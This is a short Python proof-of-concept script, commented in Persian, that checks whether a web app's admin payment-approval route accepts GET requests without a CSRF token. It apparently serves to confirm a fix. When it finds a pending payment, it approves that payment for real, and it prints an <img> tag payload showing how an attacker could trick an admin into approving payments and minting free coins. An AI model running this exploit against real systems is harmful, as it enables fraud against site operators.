"""
PoC #2 — CSRF روی عملیات‌های GET
=================================
باگ: تغییر وضعیت‌ها (تأیید پرداخت، ban کاربر، لغو سفارش) با متد GET انجام می‌شود.
     محافظ CSRF فقط روی POST/PUT/DELETE فعال است، پس GET هیچ توکنی نمی‌خواهد.
نتیجه: مهاجم با یک لینک/تگ <img> می‌تواند ادمین را وادار به تأیید پرداخت (صدور سکه‌ی مفت)
       یا ban کردن یک کاربر کند.

سناریوی واقعیِ سکه‌ی مفت:
  ۱. مهاجم با اکانت خودش یک PaymentRequest می‌سازد (id را یادداشت می‌کند).
  ۲. ادمین را به آدرس  /admin/payments/<id>/approve  می‌کشاند.
  ۳. بدون هیچ توکنی، سکه‌ها به اکانت مهاجم اضافه می‌شود.

امید: نسخه‌ی قدیمی -> VULNERABLE ، نسخه‌ی پچ‌شده -> BLOCKED (405/redirect)
"""
from config import BASE_URL, ADMIN, login
import requests


def main():
    admin = login(ADMIN)

    # پیدا کردن یک پرداخت pending (اگر وجود داشته باشد)
    page = admin.get(f"{BASE_URL}/admin/payments?status=pending").text
    import re
    m = re.search(r"/admin/payments/(\d+)/approve", page)

    if not m:
        # حتی بدون پرداخت واقعی، بررسی می‌کنیم آیا GET اصلاً پذیرفته می‌شود یا نه
        probe = admin.get(f"{BASE_URL}/admin/payments/999999/approve", allow_redirects=False)
        if probe.status_code in (302, 200):
            print("[VULNERABLE] مسیر approve با GET پاسخ می‌دهد (بدون توکن CSRF).")
            print("             حمله: <img src='%s/admin/payments/1/approve'>" % BASE_URL)
        else:
            print("[SECURE] مسیر approve با GET رد شد (نیاز به POST + توکن دارد).")
        return

    pid = m.group(1)
    r = admin.get(f"{BASE_URL}/admin/payments/{pid}/approve", allow_redirects=False)

    if r.status_code in (302, 200):
        print(f"[VULNERABLE] پرداخت #{pid} با یک GET ساده (بدون توکن) تأیید شد!")
        print("             این یعنی صدور سکه بدون هیچ CSRF token.")
    else:
        print(f"[SECURE] درخواست GET برای تأیید پرداخت #{pid} رد شد (status={r.status_code}).")


if __name__ == "__main__":
    main()
